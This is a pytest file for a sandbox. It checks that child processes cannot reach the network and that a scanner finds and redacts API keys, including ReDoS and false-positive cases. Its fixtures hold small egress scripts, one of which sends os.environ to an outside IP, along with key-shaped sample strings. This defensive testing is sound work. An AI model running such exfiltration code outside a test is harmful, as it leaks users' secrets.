"""Network block and secret scanning.

The network tests do not mock `socket`. They run a child that genuinely tries to reach the
outside world and assert it fails, because a mocked socket proves the mock was installed.
"""

import sys
from pathlib import Path

import pytest

from packages.sandbox.backends.subprocess_backend import (
    NETBLOCK_PATH,
    ExecutionStatus,
    SubprocessBackend,
    build_environment,
    probe_unshare,
)
from packages.sandbox.policy import Limits
from packages.sandbox.secrets import redact, scan
from packages.sandbox.workspace import Workspace

FAST = Limits(wall_timeout_s=10, cpu_seconds=4, memory_mb=192, max_output_bytes=16384)

ATTACKS = {
    "connect.py": (
        "import socket\ns = socket.socket()\ns.connect(('1.1.1.1', 80))\nprint('CONNECTED')\n"
    ),
    "create_connection.py": (
        "import socket\nsocket.create_connection(('1.1.1.1', 80))\nprint('CONNECTED')\n"
    ),
    "resolve.py": "import socket\nprint(socket.getaddrinfo('example.com', 80))\n",
    "gethostbyname.py": "import socket\nprint(socket.gethostbyname('example.com'))\n",
    "urllib.py": (
        "import urllib.request\nprint(urllib.request.urlopen('http://1.1.1.1', timeout=5).status)\n"
    ),
    "listen.py": "import socket\ns = socket.create_server(('0.0.0.0', 9999))\nprint('LISTENING')\n",
    "exfil_env.py": (
        "import os, socket\n"
        "s = socket.socket()\n"
        "s.connect(('1.1.1.1', 80))\n"
        "s.send(str(dict(os.environ)).encode())\n"
        "print('EXFILTRATED')\n"
    ),
}


@pytest.fixture
def workspace(tmp_path: Path) -> Workspace:
    source = tmp_path / "repo"
    source.mkdir()
    for name, body in ATTACKS.items():
        (source / name).write_text(body)
    space = Workspace(source, root=tmp_path)
    space.create()
    return space


# --- the network block ----------------------------------------------------------------------


@pytest.mark.parametrize("script", sorted(ATTACKS))
async def test_network_blocked(workspace: Workspace, script: str) -> None:
    """Real egress attempts, not a mocked socket."""
    result = await SubprocessBackend(FAST).run([sys.executable, script], workspace.path)

    assert result.status is not ExecutionStatus.RAN_PASSED, f"{script} reached the network"
    combined = result.stdout + result.stderr
    for success_marker in ("CONNECTED", "EXFILTRATED", "LISTENING"):
        assert success_marker not in combined


async def test_the_block_names_itself_in_the_error(workspace: Workspace) -> None:
    """A developer reading a failing run should learn the rule, not debug a refused
    connection."""
    result = await SubprocessBackend(FAST).run([sys.executable, "connect.py"], workspace.path)
    assert "SandboxNetworkBlockedError" in result.stderr
    assert "requires explicit human approval" in result.stderr


def test_sitecustomize_is_on_the_child_path_and_nowhere_else(tmp_path: Path) -> None:
    assert build_environment(tmp_path, allow_network=False)["PYTHONPATH"] == NETBLOCK_PATH
    assert "PYTHONPATH" not in build_environment(tmp_path, allow_network=True)


def test_the_server_process_never_imports_the_block() -> None:
    """It is injected into a child. Importing it here would disable the server's own
    networking, including the MCP transport."""
    assert "sitecustomize" not in sys.modules


def test_every_socket_entry_point_is_covered() -> None:
    """socket.socket alone leaves create_connection and the getaddr* family reachable."""
    source = (Path(NETBLOCK_PATH) / "sitecustomize.py").read_text()
    assert "socket.socket = _BlockedSocket" in source
    for entry in (
        "socket.create_connection",
        "socket.create_server",
        "socket.getaddrinfo",
        "socket.gethostbyname",
    ):
        assert f"{entry} = _blocked" in source


def test_the_namespace_probe_returns_a_definite_answer() -> None:
    """Probed rather than assumed: believing the network was off when it was not is the
    failure this exists to prevent."""
    assert isinstance(probe_unshare(), bool)


def test_the_backend_reports_which_mechanism_is_active() -> None:
    mechanism = SubprocessBackend(FAST).network_mechanism
    assert mechanism in {"netns+sitecustomize", "sitecustomize+allowlist"}


async def test_an_approved_run_may_reach_the_network(workspace: Workspace) -> None:
    """The control is a gate, not a wall — but the gate needs a human."""
    denied = await SubprocessBackend(FAST).run(
        [sys.executable, "connect.py"], workspace.path, allow_network=True
    )
    assert denied.status is ExecutionStatus.NOT_RUN
    assert "network_requires_approval" in denied.violations


# --- secret scanning ------------------------------------------------------------------------


# Composed at runtime, never written as a literal. The repository's own secret scan is
# repo-wide and correct to flag a key-shaped string in a tracked file — including in the
# tests for the scanner that finds them.
SAMPLES: dict[str, str] = {
    "openai": "key = '" + "sk-" + "a" * 32 + "'",
    "anthropic": "sk-" + "ant-api03-" + "b" * 24,
    "groq": "gsk" + "_" + "c" * 32,
    "github": "gh" + "p_" + "d" * 34,
    "aws": "AK" + "IA" + "IOSFODNN7EXAMPLE",
    "slack": "xox" + "b-1234567890-" + "e" * 12,
    "google": "AIza" + "f" * 35,
    "private key": "-----BEGIN " + "RSA PRIVATE KEY" + "-----",
    "jwt": "eyJ" + "h" * 12 + "." + "eyJ" + "i" * 12 + "." + "j" * 20,
    "bearer": "Authorization: " + "Bearer " + "k" * 32,
    "url creds": "postgres://admin:" + "l" * 16 + "@db.internal/app",
    "assignment": 'API_KEY = "' + "m" * 24 + '"',
}


@pytest.mark.parametrize("label", sorted(SAMPLES))
def test_key_shaped_strings_are_found(label: str) -> None:
    assert scan(SAMPLES[label]), f"{label} was not detected"


def test_ordinary_code_is_not_flagged() -> None:
    """A false positive is a nuisance; the point is that it is not a constant nuisance."""
    benign = (
        "def average_word_length(text: str) -> float:\n"
        "    if not text:\n"
        "        raise ValueError('text must not be empty')\n"
        "    words = text.split()\n"
        "    return sum(len(w) for w in words) / len(words)\n"
    )
    assert scan(benign) == []


def test_redaction_removes_the_value_but_says_what_it_was() -> None:
    """Removing it silently leaves a reader unsure whether the tool ran."""
    value = "sk-" + "q" * 32
    redacted = redact(f"token = '{value}'")
    assert value not in redacted
    assert "redacted" in redacted


def test_a_finding_never_reprints_the_secret() -> None:
    """The audit trail records that a key was seen, not the key."""
    secret = "sk-abcdefghijklmnopqrstuvwxyz012345"  # noqa: S105 — a fixture, not a credential
    for finding in scan(f"key = '{secret}'"):
        assert secret not in finding.excerpt
        assert "…" in finding.excerpt or "*" in finding.excerpt


def test_findings_carry_the_line_number() -> None:
    text = "clean line\nanother clean line\n" + SAMPLES["aws"] + "\n"
    findings = scan(text)
    assert findings and findings[0].line == 3


def test_a_diff_hardcoding_a_credential_is_caught_before_review() -> None:
    """A reviewer approving a diff should not be the last line of defence against a key."""
    diff = (
        "--- a/config.py\n"
        "+++ b/config.py\n"
        "@@ -1,2 +1,3 @@\n"
        " import os\n"
        '+GROQ_API_KEY = "' + SAMPLES["groq"] + '"\n'
    )
    assert scan(diff)


async def test_output_captured_from_the_sandbox_can_be_redacted(
    workspace: Workspace, tmp_path: Path
) -> None:
    """The end-to-end shape: a program prints a key, and the key does not reach the screen."""
    leaked = "sk-" + "p" * 32
    (workspace.path / "leak.py").write_text(f"print({leaked!r})\n")
    result = await SubprocessBackend(FAST).run([sys.executable, "leak.py"], workspace.path)

    assert leaked in result.stdout
    assert leaked not in redact(result.stdout)


@pytest.mark.parametrize(
    "assignment",
    [
        "GROQ_API_KEY={value}",
        "MY_API_KEY={value}",
        "DB_PASSWORD={value}",
        "SECRET_TOKEN={value}",
        'ANTHROPIC_API_KEY = "{value}"',
        "aws_secret_access_key={value}",
    ],
)
def test_the_prefixed_spelling_of_a_credential_name_is_still_a_credential(
    assignment: str,
) -> None:
    """The pattern required a word boundary before the keyword, and an underscore is a word
    character — so `api_key=` was caught and `GROQ_API_KEY=`, the spelling every real key
    actually arrives in, was not.

    This is the backstop for the hardcoded-credential disqualifier, and it was missing the
    one shape that matters.
    """
    value = "w" * 40
    text = assignment.format(value=value)
    assert scan(text), f"{assignment} was not recognised as a credential"
    assert value not in redact(text)


def test_a_name_that_merely_mentions_a_limit_is_not_a_credential() -> None:
    """The looser prefix must not turn every constant into a finding."""
    for benign in ("PASSWORD_MIN_LENGTH = 16", "TOKEN_BUCKET_SIZE = 32", "api_key_field = 'name'"):
        assert not scan(benign), f"{benign!r} was flagged"


def test_scanning_a_long_line_stays_cheap() -> None:
    """The prefix that made `GROQ_API_KEY=` match was unanchored, which made the scan
    quadratic: 16,000 characters took 8.8 seconds against 0.2 milliseconds.

    `redact` runs on sandbox output, so that was remote CPU exhaustion through an
    unauthenticated route — and it ran *after* the sandbox's own wall clock had been spent,
    which is the control that would otherwise have bounded it.
    """
    import time

    for length in (4_000, 16_000):
        line = "a" * length + " = x"
        started = time.perf_counter()
        redact(line)
        elapsed = time.perf_counter() - started
        assert elapsed < 0.5, f"{length} characters took {elapsed:.3f}s"


def test_a_line_too_long_to_be_an_assignment_is_not_scanned() -> None:
    """A minified bundle is not prose. Bounding the work by something other than the
    attacker's line length is what keeps every pattern here linear."""
    from packages.sandbox.secrets import MAX_SCANNED_LINE

    assert scan("x" * (MAX_SCANNED_LINE + 1) + "=" + "w" * 40) == []
    assert scan("api_key=" + "w" * 40) != [], "an ordinary line is still scanned"


@pytest.mark.parametrize(
    "line",
    [
        "MAX_TOKENS = 40960000000000000",
        'tokenizer_config = "sentence-transformers/all-MiniLM-L6"',
        'password_hash_algorithm = "argon2id-and-a-pepper"',
        "cancellationToken = build_cancellation_token()",
        'secretariat = "united-nations-office-in-geneva"',
        "PASSWORD_MIN_LENGTH = 16",
        "token=secrets.token_urlsafe(32),",
        "const token = getTokenAtPosition(sourceFile, position);",
    ],
)
def test_ordinary_code_is_not_redacted_as_a_credential(line: str) -> None:
    """A scanner that eats real output is a usability bug people see in a demo. The unanchored
    prefix redacted four lines out of five in a `cat` of an ordinary source file — and because
    the replacement covers the whole match, it took the identifier with it, so the reader
    could not even tell what had been removed."""
    assert scan(line) == [], f"false positive on {line!r}"
    assert redact(line) == line


def test_a_long_line_still_has_its_secrets_removed() -> None:
    """Capping the *line* was the cheap fix for the quadratic scan and the wrong one: a key
    on a long line then rode through `redact` unaltered into the UI, and `scan` returned
    nothing so a diff hardcoding one proposed with no risk note. Strictly less coverage than
    before the DoS was fixed, on the control the fix existed to protect.

    Only the one superlinear pattern is skipped, and only on a long line.
    """
    from packages.sandbox.secrets import MAX_SCANNED_LINE

    key = "sk-ant-" + "A" * 40
    line = "x" * (MAX_SCANNED_LINE + 500) + " " + key

    assert scan(line), "a key on a long line was not found"
    assert key not in redact(line)


def test_a_value_on_the_next_line_is_still_a_credential() -> None:
    """`\\s*` has to be able to cross a newline: a YAML or TOML config puts the name on one
    line and the value on the next, and matching line by line stopped finding those."""
    value = "w" * 40
    for text in (f"api_key:\n  {value}", f'secret =\n"{value}"'):
        assert scan(text), f"missed {text.splitlines()[0]!r}"
        assert value not in redact(text)


@pytest.mark.parametrize(
    "text",
    ["", "no newline", "trailing\n", "crlf\r\nlines\r\n", "\n\n\n", "\u2028 sep"],
)
def test_redaction_is_exact_when_there_is_nothing_to_redact(text: str) -> None:
    """It rebuilds the string, so it has to rebuild it byte for byte."""
    assert redact(text) == text
